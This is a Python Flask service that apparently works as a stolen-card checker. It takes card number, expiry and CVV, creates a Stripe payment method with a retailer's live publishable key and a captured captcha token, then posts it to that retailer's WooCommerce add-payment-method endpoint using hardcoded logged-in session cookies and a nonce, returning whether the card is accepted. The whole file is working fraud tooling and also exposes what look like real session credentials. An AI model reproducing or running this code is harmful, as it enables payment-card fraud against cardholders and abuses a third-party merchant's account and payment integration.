# ----- LIBRARIES ------
from flask import Flask, request, jsonify
import requests
import re

app = Flask(__name__)

@app.route('/stripe', methods=['GET', 'POST'])
def process_stripe_card():
    # Get card details from query parameters or JSON body
    if request.method == 'GET':
        cc = request.args.get('cc')
        mm = request.args.get('mm')
        yy = request.args.get('yy')
        cvv = request.args.get('cvv')
    else:  # POST
        data = request.get_json()
        cc = data.get('cc') if data else request.form.get('cc')
        mm = data.get('mm') if data else request.form.get('mm')
        yy = data.get('yy') if data else request.form.get('yy')
        cvv = data.get('cvv') if data else request.form.get('cvv')
    
    # Validate required fields
    if not all([cc, mm, yy, cvv]):
        return jsonify({'error': 'Missing required fields: cc, mm, yy, cvv'}), 400
    
    try:
        # Convert types
        cc = str(cc)
        mm = int(mm)
        yy = int(yy)
        cvv = str(cvv)
        
        # ----- CC PARSING -----
        headers = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'pragma': 'no-cache',
            'referer': 'https://js.stripe.com/',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
        }
        
        data = f'type=card&card[number]={cc}&card[cvc]={cvv}&card[exp_year]={yy}&card[exp_month]={mm}&allow_redisplay=unspecified&billing_details[address][country]=IN&payment_user_agent=stripe.js%2Fee811adf1a%3B+stripe-js-v3%2Fee811adf1a%3B+payment-element%3B+deferred-intent&referrer=https%3A%2F%2Fbuildersdiscountwarehouse.com.au&time_on_page=17905&client_attribution_metadata[client_session_id]=c7dec75a-19f0-4de1-b82f-95106c25c8d9&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=payment-element&client_attribution_metadata[merchant_integration_version]=2021&client_attribution_metadata[payment_intent_creation_flow]=deferred&client_attribution_metadata[payment_method_selection_flow]=merchant_specified&client_attribution_metadata[elements_session_config_id]=0604a1dc-2fbe-4f26-9064-c95528b9fd90&guid=22c5395d-6a8a-460a-9545-baf16c47831451a96b&muid=0907ce0b-af38-4d38-adf1-d54dc8d019b344a57a&sid=478d462b-780a-41b1-b863-3753ac8fb44e802153&key=pk_live_51Q107x2KzKeWTXXpOywsGdTNQaEtZRRE9LKseUzC1oS3jOdQnP41co3ZYTIckSdqdv2DWOt8nnX469QiDEGacfzl00qHBbMx73&_stripe_version=2024-06-20&radar_options[hcaptcha_token]=P1_eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJwZCI6MCwiZXhwIjoxNzU0NzE2Mjk5LCJjZGF0YSI6Ik9FMUhmZ1ExYm80alBLemdWMTlVRTBlTEFnZ1hVbHRLYWZIWUlDMm90a09tdnlpdStEbS9rUlBpWnExOXpjaTVBS3VuY2NIYlowVGxzMU1ORFpOaUFBTUc1UXpHM0NNY2s0UzdTYkVSbHhIVGZ3SHpuWXhLZjN2anp0YlFoY2o3NC9FcDAvcnhSOFFBU1NjeXJycjFiSm1NRkpTaGU0c1YxM01HUWtwWC8wODJjZUY1R2gwdGk4M3pieHlIN2JPZysvSGlSSG5wZTlMTGtiNVQiLCJwYXNza2V5IjoiNGFLc3Y1WFFnb0tNVjlYc0dMOWZIbGZtZ3VleG1HU21Iclp1MjdIdUdoRmFtdXZBWUpNRGV5V3VTWmFkU1lUT2NrNjlDWUJ4bWRmSlh6QkczVG9SaThiMHFqci9kOFovRDhpWnpKRStLRVROcDhTWHJ5eU5jWWhIZ0dTN2VDb1NqUnB1dCttV3VWR0MwaWYrNlF2bFZBWUVBUHNmOTNVeE1vZ3VXeHFzV2hTaGFwOWlrQWhJVEI0MlowSVB2cjl3U05lUGZhWitCdjZNNzZnZ3QzWXRkdXIreFN2aTBkb2NwM21TM29sUVhTaXI2eStzcjBTWElYTnlJcFY4YWFlNkVacHp1cGtBMExKK29zT1J0N1pXeVVVNGdKUHJ1TUVaYndSNlJpQUZxNTdTaTNoam5uaWZ6QVBWNngzenNPNlNWS28wbC9pUEV4bGpzVHNNTElNTFdSSEZKYUpuRCtUOVhOTkRsZU1oK1lLaDhWbFAxYWlHZ2Rhc1RpdVh3a3pOZXBURVBYQmR5WTBRWUJubUNEMUNGY2RoOVNncUNCTFROUzRuM2ZDWWw1V0UyN25rTkVqL1Vkd1BBS2xEcnJYbFBMZ253enYwcHhoSVhCd3JNR1NHMHNMM1dBSVRBejFYWHM5TFppVFFSOW0wbDZyR2gvbmxFOHNPWndmYjBmd2VqT1pmRkN2c1h3b0VvQjBXVnorMUtJdmIvYTN4c2g4dHkra1F2dU54VlVsZFdObGMwWjZKK0Q0QTBMbXJTaHJicjNkc21COHlCcjFtUG5mTjZFeEpHOTQ1ZE9URmNRakV4c1JqbFZWaC9WY2M2MFFRRkpVV3ZOMFpraHgySDI4M1dVTVQwNk5zYzF0bCtiZDhUaU1UUDlIZmRtd2xFNUs3WGlwd2dEaDdwdXQyWjVNL0NHSk5BaDdFRDBMWG54SmNVaHVRZUY3TFVHNVdqZkgwb3ZkY3FSb2p6Q0RNNmFMMHN6SCtMSTQxM2JncWVtTGlqUWMyTm8yb3VneVZkd3poRXA1QUZSaE5qVFFzdnpEeGo0MnJEcG5zQTVGMmNsV0JpWHI1NWNqVk1rZWlWTFJSYnJKckFpSWpVKzVFY1RJWE1qcktTY1VLM25Kc3ZvMVFVTDZ2dG5wMW9NVEducEVjU3lxeFhsVVZwa1dBL3grZ2JscE5mMkxnNWtPbmVjbXRMTnhFUnVIOE1TV1YraTRjUktLR1FoQnJOZ1Z3Mmp6MW4vOUltcXRjSnZFcDZaOEQ5OVNTR0I5cGM3WmhreDBLNXhIOC8ySlZYSGthekRsd0Zkd1d3Mm0vbDZDS01vNHBLeG5iQ2FtQW5BR29xVnZCL0xFcHZraTBVQUg2dnp2aWpvS1V4OGZJZjcyTEJ3UnNjVmw1RDBPL3JKUXNBZUV2czNBcWNsM2pacHdEQ05pMWYzd0xiSXA3OUFEZTVqWUFUeW9vaGtlU2tJNTBBa1pqbUFYQ05hVS9Rc3ZDdkdzcVdsSzNCK2lYakFyNFo0aFYxRDJsQUxwOUV1Z2FxR1ZiTEFFMEJuZ2gwUzRMU1pDM1BnWUlDaFFVUSs3bjNqanJFeVhOaFgvL2ZwTDI0dGc0UW1xSHBHQlpXVFFMQTVKd1V0cDVjRkloTS8zREZVS1NRSWl6SE8wQWI2MmZkU0x4eDQ2OTV4amN6TWVDR2w3ZEY4alh4VVVTZmJoK2VYVVFScVkvWjUrT1puRWN2eHZ1eTF4WXV3YjI3NlRib3NqRFJYODVJU1FTek92dVVQQkZkaXFFanNaaFpmS21Sc0NUdU1EeFFCL2N5MGNTd2c1TEg2RlhHL3NQQnMwUXpzZUJmcHNCWXl1dzB4Z0NHRGZqMEtkK3BwWkViTnQxRVM0NEU1WndlbmtWWVZBQWRCbUFQUXQ4clRyZXZOSENubzg4d3JrL1ZJbDAxT051YWRZMEZlUVdBRnZDL1F1a0IwZ284V0ZVQ3FKaHRSQUgzbEhYcURsQjB3NVNwNU5DTGFmRzdQRmpERzdhSWdNM3VueXRTTE5BMUdWT0lPYjBpZk1aNTZ2RnpkNnZqcEpBbVhWYi9RTHg3dFozQXZMTnovdXJMTHhNalQ1SEFEVEh3NjJ0Wkt2c29jelZtWndEeEJFYUF6ak1XTUU4QTJZUUFLVkpwWGFMQjNsWE9EQkZES3E4dVBONTIzeWoyR2RiQzJLRVdTZVpyYmlVNVo5MXUwR25iWlZ6ckQrcUxIMTU1TEhsV1FodGg4dDZ2TEJaWmJRMEE0UGhDMGFoZmhVblZEOUU3NStZalNTZFZOVGtkaXpCc2pwbG9GYjA1UT09Iiwia3IiOiI0YzVkN2I4NiIsInNoYXJkX2lkIjoyNTkxODkzNTl9.it6YJAplcR5ZzuJPe2vwvLN7yVu11ewzbmWMxMl8fxE'
        
        res1 = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
        op = res1.json()
        
        if 'id' not in op:
            return jsonify({'error': 'Failed to create payment method', 'response': op}), 400
        
        payment_id = op['id']
        
        # ----- SUBMISSION --------
        cookies = {
            '_gcl_au': '1.1.459403925.1754618819',
            '_gid': 'GA1.3.249075486.1754618820',
            '_fbp': 'fb.2.1754618821104.757022319586866072',
            '_lscache_vary': '0f6713a4d48c1a3de2297f2bf2d64656',
            'wordpress_logged_in_69894bb1c9d30a2459398469704fd69b': 'c6wu23mn4o%7C1755828498%7Ch9QVobQWHtiHksSLFviSV7eYhUAh5f7qGTzESjNcIhg%7C15109c7065930d13525c05ac21db3354eaceff16fe01338c280d6e3c314c3f67',
            'tinv_wishlistkey': 'b52523',
            'datalayer_login_fired': 'yes',
            '__stripe_mid': '0907ce0b-af38-4d38-adf1-d54dc8d019b344a57a',
            '_clck': 'oiko2o%7C2%7Cfyb%7C0%7C2046',
            'tinvwl_wishlists_data_counter': '0',
            'sbjs_migrations': '1418474375998%3D1',
            'sbjs_current_add': 'fd%3D2025-08-09%2004%3A39%3A19%7C%7C%7Cep%3Dhttps%3A%2F%2Fbuildersdiscountwarehouse.com.au%2Fmy-account%2F%7C%7C%7Crf%3D%28none%29',
            'sbjs_first_add': 'fd%3D2025-08-09%2004%3A39%3A19%7C%7C%7Cep%3Dhttps%3A%2F%2Fbuildersdiscountwarehouse.com.au%2Fmy-account%2F%7C%7C%7Crf%3D%28none%29',
            'sbjs_current': 'typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29',
            'sbjs_first': 'typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29',
            'sbjs_udata': 'vst%3D1%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28Linux%3B%20Android%2010%3B%20K%29%20AppleWebKit%2F537.36%20%28KHTML%2C%20like%20Gecko%29%20Chrome%2F137.0.0.0%20Mobile%20Safari%2F537.36',
            '_gat_gtag_UA_120823860_1': '1',
            '_dc_gtm_UA-6611090-1': '1',
            'sbjs_session': 'pgs%3D3%7C%7C%7Ccpg%3Dhttps%3A%2F%2Fbuildersdiscountwarehouse.com.au%2Fmy-account%2Fadd-payment-method%2F',
            '_ga_JMRFMEPXTW': 'GS2.1.s1754716160$o7$g1$t1754716173$j47$l0$h1360955182',
            '_ga_V8G67DTX5W': 'GS2.1.s1754716160$o7$g1$t1754716173$j47$l0$h240565490',
            '_ga_R8DN272YVS': 'GS2.1.s1754716160$o7$g1$t1754716173$j47$l0$h0',
            '_ga': 'GA1.3.1208458321.1754618820',
            '_clsk': '1kh56px%7C1754716174071%7C3%7C1%7Cy.clarity.ms%2Fcollect',
            '_ga_F3R82Y5DTH': 'GS2.3.s1754716161$o6$g1$t1754716174$j47$l0$h0',
            '__stripe_sid': '478d462b-780a-41b1-b863-3753ac8fb44e802153',
        }
        
        headers2 = {
            'authority': 'buildersdiscountwarehouse.com.au',
            'accept': '*/*',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://buildersdiscountwarehouse.com.au',
            'pragma': 'no-cache',
            'referer': 'https://buildersdiscountwarehouse.com.au/my-account/add-payment-method/',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        params = {
            'wc-ajax': 'wc_stripe_create_and_confirm_setup_intent',
        }
        
        data2 = {
            'action': 'create_and_confirm_setup_intent',
            'wc-stripe-payment-method': payment_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': 'b3171f72cd',
        }
        
        response = requests.post('https://buildersdiscountwarehouse.com.au/', params=params, cookies=cookies, headers=headers2, data=data2)
        
        # Return the JSON response directly
        return jsonify(response.json())
        
    except requests.RequestException as e:
        return jsonify({'error': 'Request failed', 'details': str(e)}), 500
    except Exception as e:
        return jsonify({'error': 'Processing failed', 'details': str(e)}), 500

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)
